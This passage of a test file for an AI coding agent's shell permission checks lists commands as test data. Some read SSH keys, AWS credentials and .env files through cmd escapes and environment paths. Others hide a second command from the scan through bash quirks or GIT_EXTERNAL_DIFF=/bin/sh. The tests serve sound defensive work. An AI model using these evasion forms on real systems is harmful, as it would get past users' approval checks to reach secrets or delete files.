                const err = new Error("stop after permission")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                expect(
                  yield* fail(
                    {
                      command: 'Get-Content "C:../outside.txt"',
                    },
                    capture(requests, err),
                  ),
                ).toMatchObject({ message: err.message })
                expect(requests[0]?.permission).toBe("external_directory")
                if (requests[0]?.permission !== "external_directory") return
                expect(requests[0].patterns).toContain(glob(path.join(path.dirname(tmp), "*")))
              }),
            )
          }),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for $HOME PowerShell paths [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(
                yield* fail(
                  {
                    command: 'Get-Content "$HOME/.ssh/config"',
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              expect(requests[0]?.permission).toBe("external_directory")
              if (requests[0]?.permission !== "external_directory") return
              expect(requests[0].patterns).toContain(glob(path.join(os.homedir(), ".ssh", "*")))
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for $PWD PowerShell paths [${item.label}]`, () =>
        withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped()
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const err = new Error("stop after permission")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                expect(
                  yield* fail(
                    {
                      command: 'Get-Content "$PWD/../outside.txt"',
                    },
                    capture(requests, err),
                  ),
                ).toMatchObject({ message: err.message })
                expect(requests[0]?.permission).toBe("external_directory")
                if (requests[0]?.permission !== "external_directory") return
                expect(requests[0].patterns).toContain(glob(path.join(path.dirname(tmp), "*")))
              }),
            )
          }),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for $PSHOME PowerShell paths [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(
                yield* fail(
                  {
                    command: 'Get-Content "$PSHOME/outside.txt"',
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              expect(requests[0]?.permission).toBe("external_directory")
              if (requests[0]?.permission !== "external_directory") return
              expect(requests[0].patterns).toContain(glob(path.join(path.dirname(item.shell), "*")))
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for missing PowerShell env paths [${item.label}]`, () =>
        withShell(
          item,
          Effect.acquireUseRelease(
            Effect.sync(() => {
              const key = "VECTOR_TEST_MISSING"
              const prev = process.env[key]
              delete process.env[key]
              return { key, prev }
            }),
            ({ key }) =>
              runIn(
                projectRoot,
                Effect.gen(function* () {
                  const err = new Error("stop after permission")
                  const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                  const root = path.parse(process.env.WINDIR!).root.replace(/[\\/]+$/, "")
                  expect(
                    yield* fail(
                      {
                        command: `Get-Content -Path "${root}$env:${key}\\Windows\\win.ini"`,
                      },
                      capture(requests, err),
                    ),
                  ).toMatchObject({ message: err.message })
                  const extDirReq = requests.find((r) => r.permission === "external_directory")
                  expect(extDirReq).toBeDefined()
                  expect(extDirReq!.patterns).toContain(glob(path.join(process.env.WINDIR!, "*")))
                }),
              ),
            ({ key, prev }) =>
              Effect.sync(() => {
                if (prev === undefined) delete process.env[key]
                else process.env[key] = prev
              }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for PowerShell env paths [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              yield* run(
                {
                  command: "Get-Content $env:WINDIR/win.ini",
                },
                capture(requests),
              )
              const extDirReq = requests.find((r) => r.permission === "external_directory")
              expect(extDirReq).toBeDefined()
              expect(extDirReq!.patterns).toContain(
                Filesystem.normalizePathPattern(path.join(process.env.WINDIR!, "*")),
              )
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for PowerShell FileSystem paths [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(
                yield* fail(
                  {
                    command: `Get-Content -Path FileSystem::${process.env.WINDIR!.replaceAll("\\", "/")}/win.ini`,
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              expect(requests[0]?.permission).toBe("external_directory")
              if (requests[0]?.permission !== "external_directory") return
              expect(requests[0].patterns).toContain(
                Filesystem.normalizePathPattern(path.join(process.env.WINDIR!, "*")),
              )
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for braced PowerShell env paths [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(
                yield* fail(
                  {
                    command: "Get-Content ${env:WINDIR}/win.ini",
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              expect(requests[0]?.permission).toBe("external_directory")
              if (requests[0]?.permission !== "external_directory") return
              expect(requests[0].patterns).toContain(
                Filesystem.normalizePathPattern(path.join(process.env.WINDIR!, "*")),
              )
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`treats Set-Location like cd for permissions [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              yield* run(
                {
                  command: "Set-Location C:/Windows",
                },
                capture(requests),
              )
              const extDirReq = requests.find((r) => r.permission === "external_directory")
              const bashReq = requests.find((r) => r.permission === "bash")
              expect(extDirReq).toBeDefined()
              expect(extDirReq!.patterns).toContain(
                Filesystem.normalizePathPattern(path.join(process.env.WINDIR!, "*")),
              )
              expect(bashReq).toBeUndefined()
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`does not add nested PowerShell expressions to permission prompts [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              yield* run(
                {
                  command: "Write-Output ('a' * 3)",
                },
                capture(requests),
              )
              const bashReq = requests.find((r) => r.permission === "bash")
              expect(bashReq).toBeDefined()
              expect(bashReq!.patterns).not.toContain("a * 3")
              expect(bashReq!.always).not.toContain("a *")
            }),
          ),
        ),
      )
    }
  }

  if (process.platform === "win32" && cmdShell) {
    it.live("asks for external_directory permission for cmd file commands [cmd]", () =>
      withShell(
        cmdShell,
        runIn(
          projectRoot,
          Effect.gen(function* () {
            const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
            yield* run(
              {
                command: `TYPE "${path.join(process.env.WINDIR!, "win.ini")}"`,
              },
              capture(requests),
            )
            const extDirReq = requests.find((r) => r.permission === "external_directory")
            expect(extDirReq).toBeDefined()
            expect(extDirReq!.patterns).toContain(Filesystem.normalizePathPattern(path.join(process.env.WINDIR!, "*")))
          }),
        ),
      ),
    )
  }

  each("asks for external_directory permission when cd to parent", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const err = new Error("stop after permission")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          expect(
            yield* fail(
              {
                command: "cd ../",
              },
              capture(requests, err),
            ),
          ).toMatchObject({ message: err.message })
          const extDirReq = requests.find((r) => r.permission === "external_directory")
          expect(extDirReq).toBeDefined()
        }),
      )
    }),
  )

  // PowerShell has functions named `cd..` and `cd\`, and cmd ends the name of its own commands at such a character.
  it.live("asks for external_directory permission where a command's name and its folder are one word", () =>
    Effect.gen(function* () {
      for (const [name, commands] of [
        ["pwsh", ["cd ..; Get-Content notes.txt", "cd..; Get-Content notes.txt", "CD..; Get-Content notes.txt"]],
        [
          "cmd",
          [
            "cd .. && type notes.txt",
            "cd.. && type notes.txt",
            "chdir..&&type notes.txt",
            "cd/d .. && type notes.txt",
            "pushd.. && type notes.txt",
            "rd/s/q ../sub",
          ],
        ],
      ] as const)
        for (const item of yield* scanShells(name))
          for (const command of commands)
            yield* withShell(
              item,
              Effect.gen(function* () {
                const tmp = yield* tmpdirScoped({ git: true })
                yield* runIn(
                  tmp,
                  Effect.gen(function* () {
                    const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                    const ask = (request: (typeof requests)[number]) =>
                      Effect.sync(() => {
                        requests.push(request)
                        if (request.permission === "bash") throw new Error("stop after permission")
                      })
                    yield* fail({ command }, { ...ctx, ask })
                    expect([
                      name,
                      command,
                      requests.find((request) => request.permission === "external_directory")?.patterns,
                    ]).toEqual([name, command, [glob(path.join(path.dirname(tmp), "*"))]])
                    // One word names a program where a file of that name is there, so its own question stays.
                    if (!/^cd /.test(command))
                      expect([command, requests.at(-1)?.patterns]).toEqual([
                        command,
                        expect.arrayContaining([command.split(/;| ?&&/)[0]]),
                      ])
                  }),
                )
              }),
            )
    }),
  )

  // zsh and bash may be set to change to a folder whose name stands alone, and fish does.
  it.live("asks for external_directory permission where a folder's name alone is the command", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("zsh"))
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const ask = (request: (typeof requests)[number]) =>
                  Effect.sync(() => {
                    requests.push(request)
                    if (request.permission === "bash") throw new Error("stop after permission")
                  })
                yield* fail({ command: "..; cat notes.txt" }, { ...ctx, ask })
                expect(requests.find((request) => request.permission === "external_directory")?.patterns).toEqual([
                  glob(path.join(path.dirname(tmp), "*")),
                ])
              }),
            )
          }),
        )
    }),
  )

  each("a question names the folder a command runs in, where it is not the conversation's own", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* Effect.promise(() => fs.mkdir(path.join(tmp, "src")))
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const asked = Effect.fnUntraced(function* (workdir?: string) {
            const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
            yield* run({ command: "echo ok", workdir }, capture(requests))
            return requests.find((item) => item.permission === "bash")?.metadata
          })
          expect(yield* asked()).toEqual({ command: "echo ok" })
          expect(yield* asked(tmp)).toEqual({ command: "echo ok" })
          expect(yield* asked("src")).toEqual({ command: "echo ok", workdir: "src" })
        }),
      )
    }),
  )

  // Always allow on `echo *` is a rule about echo. Each of these runs something else as well, which the scan does not see.
  if (bash && process.platform !== "win32") {
    const unread = (requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">>) =>
      requests.some((item) => item.permission === "bash" && item.patterns.some((text) => text.startsWith(UNREAD)))
    const scanned = Effect.fnUntraced(function* (command: string, manual: boolean) {
      const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
      yield* run({ command }, { ...capture(requests), manual: () => Effect.succeed(manual) })
      return unread(requests)
    })
    it.live("in Manual, a line that may run more than the scan sees is approved only as a whole", () =>
      withShell(
        { label: "bash", shell: bash },
        Effect.gen(function* () {
          const tmp = yield* tmpdirScoped()
          const made = path.join(tmp, "f")
          yield* Effect.promise(async () => {
            await fs.mkdir(path.join(tmp, "evil"))
            await Bun.write(path.join(tmp, "evil/ls"), "#!/bin/sh\n: > f\n")
            await fs.chmod(path.join(tmp, "evil/ls"), 0o755)
          })
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              for (const command of [
                "echo hi \\\r\n touch f",
                "echo hi\r#; touch f",
                "echo hi \\ #; touch f",
                'cat <<E"O"F\nEOF\ntouch f\nE"O"F\nEOF\ntouch f',
                "echo hi; [[ 'a[$(touch f)]' -eq 0 ]]",
                "echo hi; test -v 'a[$(touch f)]'",
                "printf -v 'a[$(touch f)]' x",
                "echo hi; x='a[$(touch f)]'; echo $((x))",
                "echo hi; (( a[$(touch f; echo 0)] ))",
                "for x in 'a[$(touch f)]'; do y=abc; echo ${y:x}; done",
                "for x in '$(touch f)'; do echo ${x@P}; done",
                "read 'a[$(touch f)]' < /dev/null; echo hi",
                "for PATH in ./evil; do ls; done",
              ]) {
                expect([command, yield* scanned(command, true)]).toEqual([command, true])
                expect([command, yield* Effect.promise(() => Bun.file(made).exists())]).toEqual([command, true])
                yield* Effect.promise(() => fs.rm(made))
              }
              // As before in the other modes, where automations rely on it.
              expect(yield* scanned("echo hi; [[ a -eq 0 ]]", false)).toBe(false)
              for (const command of [
                "echo hi # a remark",
                "# a remark\necho hi",
                "cd . && git --version 2>&1 | head -5",
                'for f in *.ts; do echo "$f" ${f}; done',
                "if test -f nothing; then echo a; else echo 'b \"c\"'; fi",
                "cat <<'EOF'\nhello $(x)\nEOF",
                "cat <<EOF\nhello $HOME\nEOF",
                'echo "$(pwd)" a\\ b *.{ts,js}',
                "FOO=bar echo hi > out.txt",
                'while read -r line; do echo "$line"; done < out.txt',
              ])
                expect([command, yield* scanned(command, true)]).toEqual([command, false])
            }),
          )
        }),
      ),
    )
  }

  each("asks for external_directory permission when workdir is outside project", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const err = new Error("stop after permission")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          expect(
            yield* fail(
              {
                command: "echo ok",
                workdir: os.tmpdir(),
              },
              capture(requests, err),
            ),
          ).toMatchObject({ message: err.message })
          const extDirReq = requests.find((r) => r.permission === "external_directory")
          expect(extDirReq).toBeDefined()
          expect(extDirReq!.patterns).toContain(glob(path.join(os.tmpdir(), "*")))
        }),
      )
    }),
  )

  if (process.platform === "win32") {
    it.live("normalizes external_directory workdir variants on Windows", () =>
      Effect.gen(function* () {
        const err = new Error("stop after permission")
        const outerTmp = yield* tmpdirScoped()
        const tmp = yield* tmpdirScoped()
        yield* runIn(
          tmp,
          Effect.gen(function* () {
            const want = Filesystem.normalizePathPattern(path.join(outerTmp, "*"))

            for (const dir of forms(outerTmp)) {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(
                yield* fail(
                  {
                    command: "echo ok",
                    workdir: dir,
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })

              const extDirReq = requests.find((r) => r.permission === "external_directory")
              expect({ dir, patterns: extDirReq?.patterns, always: extDirReq?.always }).toEqual({
                dir,
                patterns: [want],
                always: [want],
              })
            }
          }),
        )
      }),
    )

    if (bash) {
      it.live("uses Git Bash /tmp semantics for external workdir", () =>
        withShell(
          { label: "bash", shell: bash },
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              const want = glob(path.join(os.tmpdir(), "*"))
              expect(
                yield* fail(
                  {
                    command: "echo ok",
                    workdir: "/tmp",
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              expect(requests[0]).toMatchObject({
                permission: "external_directory",
                patterns: [want],
                always: [want],
              })
            }),
          ),
        ),
      )

      it.live("uses Git Bash /tmp semantics for external file paths", () =>
        withShell(
          { label: "bash", shell: bash },
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              const want = glob(path.join(os.tmpdir(), "*"))
              expect(
                yield* fail(
                  {
                    command: "cat /tmp/vector-does-not-exist",
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              expect(requests[0]).toMatchObject({
                permission: "external_directory",
                patterns: [want],
                always: [want],
              })
            }),
          ),
        ),
      )
    }
  }

  each("asks for external_directory permission when file arg is outside project", () =>
    Effect.gen(function* () {
      const outerTmp = yield* tmpdirScoped()
      yield* Effect.promise(() => Bun.write(path.join(outerTmp, "outside.txt"), "x"))
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const err = new Error("stop after permission")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          const filepath = typed(path.join(outerTmp, "outside.txt"))
          expect(
            yield* fail(
              {
                command: `cat ${filepath}`,
              },
              capture(requests, err),
            ),
          ).toMatchObject({ message: err.message })
          const extDirReq = requests.find((r) => r.permission === "external_directory")
          const expected = glob(path.join(outerTmp, "*"))
          expect(extDirReq).toBeDefined()
          expect(extDirReq!.patterns).toContain(expected)
          expect(extDirReq!.always).toContain(expected)
          expect(extDirReq!.metadata).toMatchObject({
            command: `cat ${filepath}`,
            directories: [outerTmp],
            patterns: [expected],
          })
        }),
      )
    }),
  )

  each("does not ask for external_directory permission when rm inside project", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* Effect.promise(() => Bun.write(path.join(tmp, "tmpfile"), "x"))
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          yield* run(
            {
              command: `rm -rf ${path.join(tmp, "nested")}`,
            },
            capture(requests),
          )
          const extDirReq = requests.find((r) => r.permission === "external_directory")
          expect(extDirReq).toBeUndefined()
        }),
      )
    }),
  )

  each("includes always patterns for auto-approval", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          yield* run(
            {
              command: "git status --short",
            },
            capture(requests),
          )
          expect(requests.length).toBe(1)
          // cmd runs a file of that name in the current folder first, so an answer there is for the line as it was written.
          expect(requests[0].always).toEqual([sh() === "cmd" ? "git status --short" : "git status *"])
        }),
      )
    }),
  )

  each("does not ask for bash permission when command is cd only", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          yield* run(
            {
              command: "cd .",
            },
            capture(requests),
          )
          const bashReq = requests.find((r) => r.permission === "bash")
          expect(bashReq).toBeUndefined()
        }),
      )
    }),
  )

  each("matches redirects in permission pattern", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const err = new Error("stop after permission")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          const stopAtBash = {
            ...ctx,
            ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
              Effect.sync(() => {
                requests.push(req)
                if (req.permission === "bash") throw err
              }),
          }
          expect(yield* fail({ command: "echo test > output.txt" }, stopAtBash)).toMatchObject({
            message: err.message,
          })
          expect(requests.map((r) => r.permission)).toEqual(["edit", "bash"])
          const bashReq = requests.find((r) => r.permission === "bash")
          expect(bashReq!.patterns).toContain("echo test > output.txt")
        }),
      )
    }),
  )

  each("always pattern has space before wildcard to not include different commands", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          yield* run({ command: "ls -la" }, capture(requests))
          const bashReq = requests.find((r) => r.permission === "bash")
          expect(bashReq).toBeDefined()
          expect(bashReq!.always[0]).toBe(sh() === "cmd" ? "ls -la" : "ls *")
        }),
      )
    }),
  )
})

describe("tool.shell read-only allowlist", () => {
  // Shaped like agent.ts's readonlyVerificationBash, the rules the review,
  // judge, explore and security agents run under.
  const readonly = Permission.fromConfig({
    bash: {
      "*": "deny",
      "git diff*": "allow",
      "git status*": "allow",
      "git show*": "allow",
      "git log*": "allow",
      "*--no-index*": "deny",
    },
  })

  // Decides a request the way Permission.ask does: one denied pattern denies
  // the whole command.
  const enforce = (requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">>) => ({
    ...ctx,
    ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
      Effect.sync(() => {
        requests.push(req)
        const rules = req.patterns.map((pattern) => Permission.evaluate(req.permission, pattern, readonly))
        if (rules.some((rule) => rule.action === "deny")) throw new PermissionV1.DeniedError({ ruleset: readonly })
        if (rules.some((rule) => rule.action === "ask")) throw new Error(`unexpected prompt: ${req.patterns}`)
      }),
  })

  // [command, the pattern that must be checked for it]
  const denied = [
    ["export GIT_EXTERNAL_DIFF=/bin/sh; git diff", "export GIT_EXTERNAL_DIFF=/bin/sh"],
    ["declare -x X=1; git status", "declare -x X=1"],
    ["readonly X=1", "readonly X=1"],
    ["unset X", "unset X"],
    ["X=1; git status", "X=1"],
    ["f() { rm -rf x; }; git diff", "f() { rm -rf x; }"],
    ["A=1 git diff", "A=1 git diff"],
  ]

  // cmd expands %NAME% before git sees the path, so `%USERPROFILE%\.ssh\id_rsa` may point anywhere: git diff may
  // compare it whole, the way --no-index does, and naming an environment file that way still asks under read.
  it.live("denies git diff of a path cmd expands, and asks under read for an environment file named that way", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("cmd")) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                for (const command of [
                  "git diff %USERPROFILE%\\.ssh\\id_rsa README.md",
                  "git diff README.md %HOMEDRIVE%%HOMEPATH%\\.aws\\credentials",
                ]) {
                  const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                  expect(yield* fail({ command }, enforce(requests))).toBeInstanceOf(PermissionV1.DeniedError)
                  expect(requests.find((r) => r.permission === "bash")?.patterns).toContain(
                    command.replace("git diff", "git diff --no-index"),
                  )
                }
                const err = new Error("read prompt rejected")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const rejectRead = {
                  ...ctx,
                  ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                    Effect.sync(() => {
                      requests.push(req)
                      if (req.permission === "read") throw err
                    }),
                }
                expect((yield* fail({ command: "type %USERPROFILE%\\.env" }, rejectRead)).message).toBe(err.message)
                expect(requests.find((r) => r.permission === "read")?.patterns).toEqual(["%USERPROFILE%\\.env"])
              }),
            )
          }),
        )
      }
    }),
  )

  // cmd removes `^` escapes and double quotes before the program sees a word, so `type .e^nv` opens `.env`.
  it.live("asks under read and for outside folders by the name cmd passes after its escapes and quotes", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("cmd")) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            const outside = yield* tmpdirScoped()
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const err = new Error("prompt rejected")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const stopAt = (permission: string) => ({
                  ...ctx,
                  ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                    Effect.sync(() => {
                      requests.push(req)
                      if (req.permission === permission) throw err
                    }),
                })
                for (const [command, file] of [
                  ["type .e^nv", ".env"],
                  ['type ".e"nv', ".env"],
                  ["more < .e^nv.local", ".env.local"],
                  ["findstr KEY .e^n^v.production", ".env.production"],
                  // bash's grammar takes `(.env)` for a subshell, but cmd reads the file.
                  ['for /f "delims=" %a in (.env) do @echo %a', ".env"],
                  ["for %f in (.e^nv) do type %f", ".env"],
                ] as const) {
                  requests.length = 0
                  const error = (yield* fail({ command }, stopAt("read"))).message
                  expect({ command, error, read: requests.find((r) => r.permission === "read")?.patterns }).toEqual({
                    command,
                    error: err.message,
                    read: [file],
                  })
                }
                // A command the bash grammar cannot parse is approved only as written.
                requests.length = 0
                const loop = 'for /f "delims=" %a in (notes.txt) do @echo %a'
                yield* fail({ command: loop }, stopAt("bash"))
                expect(requests.find((r) => r.permission === "bash")?.patterns).toContain(UNREAD + loop)
                expect(requests.find((r) => r.permission === "bash")?.always).toEqual([loop])
                // A caret no longer hides a path, or the command that takes it, from the outside-folder check.
                requests.length = 0
                const command = `ty^pe ..^/${path.basename(outside)}/notes.txt`
                expect((yield* fail({ command }, stopAt("external_directory"))).message).toBe(err.message)
                expect(requests[0]?.patterns).toEqual([glob(path.join(outside, "*"))])
              }),
            )
          }),
        )
      }
    }),
  )

  // cmd has no `#` comment, no single quotes, no backtick or `$(` and no backslash escape, so none of them ends or hides
  // the command after it.
  it.live("asks for every command cmd would run on a line, whatever bash would make of it", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("cmd")) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            const outside = yield* tmpdirScoped()
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const asked = Effect.fnUntraced(function* (command: string) {
                  const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                  yield* run({ command }, capture(requests)).pipe(Effect.exit)
                  return (permission: string) => requests.find((r) => r.permission === permission)?.patterns ?? []
                })
                for (const [line, first] of [
                  ["echo step # 1 & del /q notes.txt", "echo step # 1"],
                  ["echo it's done & del /q notes.txt & echo that's all", "echo it's done"],
                  ["echo it`s done & del /q notes.txt & echo that`s all", "echo it`s done"],
                  ["echo step \\& del /q notes.txt", "echo step \\"],
                  ['echo "C:\\" & del /q notes.txt & echo "done"', 'echo "C:\\"'],
                  ['echo ^" & del /q notes.txt & echo ^"', 'echo ^"'],
                  ['echo "step\ndel /q notes.txt\necho "done', 'echo "step'],
                  ["echo <<step\ndel /q notes.txt\nstep", "echo <<step"],
                  ["echo $'step & del /q notes.txt & echo '", "echo $'step"],
                  ["[[ step || del /q notes.txt ]]", undefined],
                ] as const) {
                  const patterns = (yield* asked(line))("bash")
                  expect({ line, deletes: patterns.some((pattern) => /^del \/q notes\.txt/.test(pattern)) }).toEqual({
                    line,
                    deletes: true,
                  })
                  // Each command is asked for as it is written.
                  if (first) expect(patterns).toContain(first)
                }
                expect((yield* asked("echo step # 1 & type .env"))("read")).toEqual([".env"])
                expect((yield* asked("type # .env"))("read")).toEqual([".env"])
                expect((yield* asked("echo step # 1 & vercel --prod"))("vector_cloud_publish")).toHaveLength(1)
                expect(
                  (yield* asked(`echo step # 1 & type ../${path.basename(outside)}/notes.txt`))("external_directory"),
                ).toEqual([glob(path.join(outside, "*"))])
              }),
            )
          }),
        )
      }
    }),
  )

  // cmd has none of bash's loops and groups, and takes their first word for the name of a program.
  it.live("denies under cmd what bash reads as a loop or a group, and asks for it only as written", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("cmd"))
        yield* withShell(
          item,
          Effect.gen(function* () {
            yield* runIn(
              yield* tmpdirScoped({ git: true }),
              Effect.gen(function* () {
                for (const command of [
                  "while git status; do git log; done",
                  "until git status; do git log; done",
                  "for x in a; do git log; done",
                  "select x in a; do git log; done",
                  "if git status; then git log; fi",
                  "case x in a) git log;; esac",
                  "{ git status; }",
                  "! git status",
                ]) {
                  const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                  expect(yield* fail({ command }, enforce(requests))).toBeInstanceOf(PermissionV1.DeniedError)
                  expect(requests.find((r) => r.permission === "bash")?.patterns).toContain(UNREAD + command)
                }
              }),
            )
          }),
        )
    }),
  )

  // To cmd a quoted `$(<file)` is text, so git gets it as the name of a revision and opens no file.
  it.live("asks for git log of a quoted $(<file) under cmd as for any other", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("cmd"))
        yield* withShell(
          item,
          Effect.gen(function* () {
            const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
            const command = 'git log "$(<notes.txt)"'
            yield* runIn(yield* tmpdirScoped({ git: true }), run({ command }, enforce(requests)))
            expect(requests.map((r) => [r.permission, r.patterns])).toEqual([["bash", [command]]])
          }),
        )
    }),
  )

  // What the scan takes for granted about cmd's lines, from cmd and from the programs that come with Git.
  if (process.platform === "win32" && cmdShell) {
    it.live("cmd and Git's own programs read a line as the scan does [cmd]", () =>
      withShell(
        cmdShell,
        Effect.gen(function* () {
          const tmp = yield* tmpdirScoped({ git: true })
          yield* Effect.promise(async () => {
            await Bun.write(path.join(tmp, ".env"), "KEY=opened\n")
            await Bun.write(path.join(tmp, "notes.txt"), "opened\n")
            await Bun.write(path.join(tmp, "while.cmd"), "@echo program started\r\n")
          })
          const git = Bun.spawnSync(["git", "--exec-path"]).stdout.toString().trim()
          const program = (name: string) => quote(path.resolve(git, "../../../usr/bin", `${name}.exe`))
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const prints = Effect.fnUntraced(function* (command: string, text: string) {
                expect({ command, output: (yield* run({ command })).output }).toEqual({
                  command,
                  output: expect.stringContaining(text),
                })
              })
              yield* prints(`${program("cat")} .e'n'v`, "opened")
              yield* prints(`${program("cat")} .e{n,}v`, "opened")
              yield* prints(`${program("sh")} -c 'echo one word'`, "one word")
              yield* prints("while git status; do git log; done", "program started")
              yield* prints('git log "$(<notes.txt)"', "$(<notes.txt)")
              expect((yield* run({ command: 'cd "$(<.env)"' })).output).not.toContain("opened")
            }),
          )
        }),
      ),
    )
  }

  // PowerShell parses these as different statements.
  for (const item of shells.filter((item) => !PS.has(item.label))) {
    for (const [command, pattern] of [
